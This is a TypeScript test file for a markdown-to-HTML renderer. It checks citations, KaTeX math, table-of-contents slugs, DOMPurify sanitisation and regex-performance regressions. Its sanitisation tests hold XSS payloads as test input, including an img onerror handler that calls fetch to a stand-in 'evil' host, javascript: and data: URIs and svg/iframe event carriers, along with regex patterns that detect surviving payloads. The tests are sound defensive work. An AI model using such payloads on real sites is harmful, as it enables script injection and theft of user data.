import { describe, expect, it } from 'vitest'
import assert from 'node:assert/strict'

import { renderMarkdown, renderMarkdownWithToc } from '../markdown'

describe('renderMarkdown', () => {
  it('renders citation markers outside code blocks', () => {
    const html = renderMarkdown('Answer with source [1].')

    expect(html).toContain('<sup class="cite-marker" data-cite="1">[1]</sup>')
  })

  it('does not convert citations inside inline code', () => {
    const html = renderMarkdown('Use `ref[2]` literally.')

    expect(html).toContain('ref[2]')
    expect(html).not.toContain('data-cite="2"')
  })

  it('renders fenced code blocks with copy UI', () => {
    const html = renderMarkdown('```ts\nconst x = 1\n```')

    expect(html).toContain('code-copy-btn')
    expect(html).toContain('code-block-')
  })
})

describe('renderMarkdown sanitize (DOMPurify)', () => {
  it('strips event handlers and script tags from embedded HTML', () => {
    const html = renderMarkdown(
      '<img src=x onerror="fetch(\'https://evil/?t=1\')"><script>alert(1)</script><a href="javascript:alert(1)">link</a>',
    )

    expect(html).not.toContain('onerror')
    expect(html).not.toContain('<script')
    expect(html).not.toContain('javascript:')
    // img 标签本身保留（仅去危险属性），内容不丢
    expect(html).toContain('<img src="x">')
  })

  it('keeps normal embedded HTML and markdown links working', () => {
    const html = renderMarkdown(
      '看 [文档](https://example.com/docs) 与 <b>加粗</b> 段落',
    )

    expect(html).toContain('<a href="https://example.com/docs"')
    expect(html).toContain('<b>加粗</b>')
  })
})

// ==== 注入矩阵（audit L5：S-3 安全专项 16 例并入，与既有 sanitize/math 用例去重）====
// 既有已覆盖、不重复追加的形态：img onerror + script + javascript: href 混合输入、
// 失败行内公式夹带 <img onerror>（见上方 sanitize 与 math describe）。

/** 输出级安全断言：无存活事件处理器属性、无 javascript:/data:/vbscript: 可执行
 *  href、无 script/iframe/object/embed 标签。失败以 node:assert 报出上下文与命中
 *  片段（不使用 vitest 双参 expect——oxlint jest/valid-expect 单参约束）。 */
function assertSanitized(html: string, context: string) {
  // 事件处理器：on* 属性（排除被转义/属文本的形态——DOMPurify 会剥属性，正文中
  // 出现 "onerror" 字样且形如属性赋值才算存活）
  const forbidden: Array<[string, RegExp]> = [
    ['on* 事件处理器属性存活', /<[^>]+\son\w+\s*=/i],
    ['<script 存活', /<script/i],
    ['<iframe 存活', /<iframe/i],
    ['<object 存活', /<object/i],
    ['<embed 存活', /<embed/i],
    // javascript:/vbscript:/data:text 可执行 URI
    ['javascript: URI 存活', /href\s*=\s*["']?\s*javascript:/i],
    ['vbscript: URI 存活', /href\s*=\s*["']?\s*vbscript:/i],
    ['data:text/html URI 存活', /href\s*=\s*["']?\s*data:text\/html/i],
  ]
  for (const [label, pattern] of forbidden) {
    const hit = pattern.exec(html)
    assert(!hit, `${context}: ${label}（命中 ${hit?.[0] ?? ''}）`)
  }
}

describe('renderMarkdown injection matrix (audit L5)', () => {
  it('strips data:text/html href but keeps link text', () => {
    const html = renderMarkdown('[x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)')
    assertSanitized(html, 'data uri link')
    // 链接文本不丢（失败方向安全：能力缺失而非内容丢失）
    expect(html).toContain('x')
  })

  it('strips javascript: href but keeps link text', () => {
    const html = renderMarkdown('[点我](javascript:alert(1))')
    assertSanitized(html, 'javascript link')
    expect(html).toContain('点我')
  })

  it('routes failed display math carrying <script> through DOMPurify', () => {
    // 既有 display 失败公式用例载荷是 <img>，此处补 <script> 载荷变体
    const html = renderMarkdown('$$\\notacommand <script>alert(1)</script>$$')
    assertSanitized(html, 'display failed math')
  })

  it('sanitizes HTML injection mixed with successfully rendered math', () => {
    // KaTeX 渲染成功与否两种路径下都必须消毒
    const html = renderMarkdown('$\\frac{1}{2} <img src=x onerror="alert(1)">$')
    assertSanitized(html, 'mixed math')
  })

  it('strips event carrier family (onclick/onfocus/svg onload/iframe srcdoc/body onload)', () => {
    const html = renderMarkdown(
      '<div onclick="alert(1)">a</div><input onfocus="alert(1)"><svg onload="alert(1)"></svg>' +
        '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe><body onload="alert(1)">b</body>',
    )
    assertSanitized(html, 'event handler family')
  })

  it('does not inject content for forged placeholders with empty store', () => {
    // 空公式 store 时伪造占位符不得注入任何存活 HTML（store 缺项回退空串）
    const html = renderMarkdown('@@MATH_0_@@ @@MATH_99_@@ @@CODEBLOCK_0_@@')
    assertSanitized(html, 'forged placeholder (empty store)')
  })

  it('keeps forged placeholders inert alongside a real math store', () => {
    // 真公式先进 store（index 0），正文伪造 @@MATH_0_@@ 会回填同一份可信 KaTeX HTML
    const html = renderMarkdown('$\\frac{1}{2}$ @@MATH_0_@@ <img src=x onerror="alert(1)">')
    assertSanitized(html, 'forged placeholder (real store)')
  })

  it('renders forged @@CITE_1@@ as static sup without events', () => {
    const html = renderMarkdown('引用@@CITE_1@@测试')
    assertSanitized(html, 'forged cite')
    expect(html).toContain('cite-marker')
  })

  it('neutralizes case/newline attribute injection variants', () => {
    const html = renderMarkdown(
      '<img src=x OnErRoR=alert(1)><img src=x\nonerror="alert(1)"><a href="JaVaScRiPt:alert(1)">c</a>',
    )
    assertSanitized(html, 'case/newline variants')
  })
})

describe('renderMarkdown math (KaTeX)', () => {
  it('renders inline math with $...$', () => {
    const html = renderMarkdown('矩阵 $M \\in \\mathbb{R}^{n \\times n}$ 是正定的')

    expect(html).toContain('katex')
    expect(html).not.toContain('$M')
  })

  it('renders display math with $$...$$', () => {
    const html = renderMarkdown('公式：\n\n$$\\sum_{i=1}^{n} a_i$$\n\n结束')

    expect(html).toContain('katex-display')
  })

  it('does not treat currency-like dollars as math', () => {
    const html = renderMarkdown('价格是 $ 5 和 $ 10，共 $15。')

    // 无紧贴内容配对 → 不进 KaTeX，$ 原样保留
    expect(html).not.toContain('katex')
    expect(html).toContain('$')
  })

  it('keeps dollars inside code blocks untouched', () => {
    const html = renderMarkdown('```bash\necho $PATH and $HOME\n```')

    expect(html).not.toContain('katex')
    expect(html).toContain('$PATH')
  })

  it('falls back to raw text when KaTeX fails to parse', () => {
    const html = renderMarkdown('$\\unknowncmd{x}$')

    // 解析失败回退：原文保留（经 marked 处理），不产生红色报错块
    expect(html).toContain('$\\unknowncmd{x}$')
    expect(html).not.toContain('katex-error')
  })

  it('routes failed inline math back through DOMPurify (no XSS after sanitize)', () => {
    // 失败公式的不可信原文必须走 marked + DOMPurify 通道，不得经消毒后回填进页面
    const html = renderMarkdown('$\\notacommand <img src=x onerror="alert(1)">$')

    expect(html).not.toContain('onerror')
    expect(html).toContain('<img src="x">')
  })

  it('routes failed display math back through DOMPurify (no XSS after sanitize)', () => {
    const html = renderMarkdown('$$\\notacommand <img src=x onerror="alert(1)">$$')

    expect(html).not.toContain('onerror')
    expect(html).toContain('<img src="x">')
  })

  it('keeps surrounding text intact when inline math fails to render', () => {
    // 失败回退不能吞 lead 捕获组："有$x$公式"的"有"必须保留
    const html = renderMarkdown('有$\\notacommand{x}$公式')

    expect(html).toContain('有')
    expect(html).toContain('公式')
    expect(html).toContain('\\notacommand')
  })

  it('strips math HTML in toc text but keeps it in the heading', () => {
    const { html, toc } = renderMarkdownWithToc('## 复杂度 $O(n^2)$ 分析\n\n正文')

    // 正文标题保留 KaTeX 排版；目录纯文本（正则剥 HTML 标签）
    expect(html).toContain('katex')
    expect(toc[0]!.text).toContain('O(n')
    expect(toc[0]!.text).not.toContain('<span')
  })
})

describe('renderMarkdownWithToc', () => {
  it('injects ids into h2/h3 and returns toc entries', () => {
    const { html, toc } = renderMarkdownWithToc('## 架构\n\n正文\n\n### 部署方式\n\n正文')

    expect(toc).toEqual([
      { id: '架构', text: '架构', level: 2 },
      { id: '部署方式', text: '部署方式', level: 3 },
    ])
    expect(html).toContain('<h2 id="架构">')
    expect(html).toContain('<h3 id="部署方式">')
  })

  it('disambiguates duplicate headings with a numeric suffix', () => {
    const { toc } = renderMarkdownWithToc('## 概述\n\n## 概述\n\n## 概述')

    expect(toc.map((t) => t.id)).toEqual(['概述', '概述-1', '概述-2'])
  })

  it('keeps latin/digit characters and strips punctuation in slugs', () => {
    const { toc } = renderMarkdownWithToc('## Setup (v2.0)!\n\n正文')

    expect(toc[0]!.id).toBe('setup-v20')
  })

  it('does not inject anchors into escaped headings inside fenced code', () => {
    const { html, toc } = renderMarkdownWithToc('```\n<h2>fake heading</h2>\n```\n\n## 真标题')

    // fenced code 内容经 hljs 转义 + span 包裹（&lt;<span>h2</span>&gt;），
    // 不会出现裸 <h2>，TOC 正则不会误伤
    expect(html).toContain('hljs-name">h2</span>')
    expect(html).not.toContain('id="fake')
    expect(toc).toHaveLength(1)
    expect(toc[0]!.id).toBe('真标题')
  })

  it('falls back to a placeholder slug for symbol-only headings', () => {
    const { toc } = renderMarkdownWithToc('## ???')

    expect(toc[0]!.id).toBe('section')
  })

  it('does not mutate plain renderMarkdown output', () => {
    const html = renderMarkdown('## 未受影响')

    expect(html).toContain('<h2>未受影响</h2>')
    expect(html).not.toContain('heading-anchor')
  })
})

// ==== csv/md 公式墙线性时间（audit L5：ReDoS/二次复杂度回归墙，随注入矩阵并入）====

describe('renderMarkdown csv/md wall linearity (audit L5)', () => {
  it('renders a 10k-line currency wall linearly', () => {
    // 形如 csv/md 的货币文本墙：行内 $ 成对但内容含空格 → 不命中公式（收紧判定）
    const lines: string[] = []
    for (let i = 0; i < 10000; i++) {
      lines.push(`商品${i},单价 $ 5 和 $ 10,合计 $ 15,备注 $ ${i} 未配对 $`)
    }
    const t0 = performance.now()
    const html = renderMarkdown(lines.join('\n'))
    const elapsed = performance.now() - t0
    expect(html.length).toBeGreaterThan(0)
    assert(elapsed < 2000, `货币墙实测 实测 ${elapsed.toFixed(0)}ms，超 2000ms 预算（CI 慢跑器放宽；线性不变量见倍增比断言）`)
  })

  it('renders a pseudo-formula wall (KaTeX fail fallback) linearly', () => {
    // 每个 $..$ 都命中行内公式判定但 KaTeX 解析失败 → 原文走 marked + DOMPurify 通道
    const parts: string[] = []
    for (let i = 0; i < 5000; i++) {
      parts.push(`段落${i} $\\notacommand{v${i}}$ 尾巴`)
    }
    const t0 = performance.now()
    const html = renderMarkdown(parts.join('\n\n'))
    const elapsed = performance.now() - t0
    expect(html.length).toBeGreaterThan(0)
    assert(elapsed < 2000, `伪公式墙实测 实测 ${elapsed.toFixed(0)}ms，超 2000ms 预算（CI 慢跑器放宽；线性不变量见倍增比断言）`)
  })

  it('renders a 200k unpaired-dollar flood linearly', () => {
    // ReDoS 高危形态：超长行 + 密集 $ 洪泛（惰性量词回溯风险面）
    const text = '$'.repeat(100000) + ' 尾随内容 ' + '$'.repeat(100000)
    const t0 = performance.now()
    const html = renderMarkdown(text)
    const elapsed = performance.now() - t0
    expect(html.length).toBeGreaterThan(0)
    assert(elapsed < 2000, `$ 洪泛实测 实测 ${elapsed.toFixed(0)}ms，超 2000ms 预算（CI 慢跑器放宽；线性不变量见倍增比断言）`)
  })

  it('renders a csv content wall with doubling-ratio linearity check', () => {
    // 线性双验证：①倍增比——输入翻倍耗时须约翻倍（排除二次回溯）；②校准规模
    // 绝对阈值。成功 KaTeX 渲染常数较重（~0.13ms/行，实测倍增比 ≈1），二次
    // 复杂度下 8000 行会到分钟级，0.5s@2000 行 + 倍增比 2.5 足以区分。
    const csvWall = (rows: number): string => {
      const out: string[] = []
      for (let i = 0; i < rows; i++) {
        out.push(`"${i}","description with $dollar$ and,comma","$\\frac{${i}}{2}$","尾"`)
      }
      return out.join('\n')
    }
    const timed = (rows: number): number => {
      const t0 = performance.now()
      const html = renderMarkdown(csvWall(rows))
      expect(html.length).toBeGreaterThan(0)
      return performance.now() - t0
    }
    const ms2000 = timed(2000)
    const ms4000 = timed(4000)
    assert(ms2000 < 2000, `csv 墙@2000 行实测 ${ms2000.toFixed(0)}ms，CI 预算放宽至 2000`)
    const ratio = ms4000 / Math.max(ms2000, 1)
    assert(ratio < 2.5, `倍增比实测 ${ratio.toFixed(2)}（线性应 <2.5） 实测 ${ratio}，限 2.5`)
  })
})
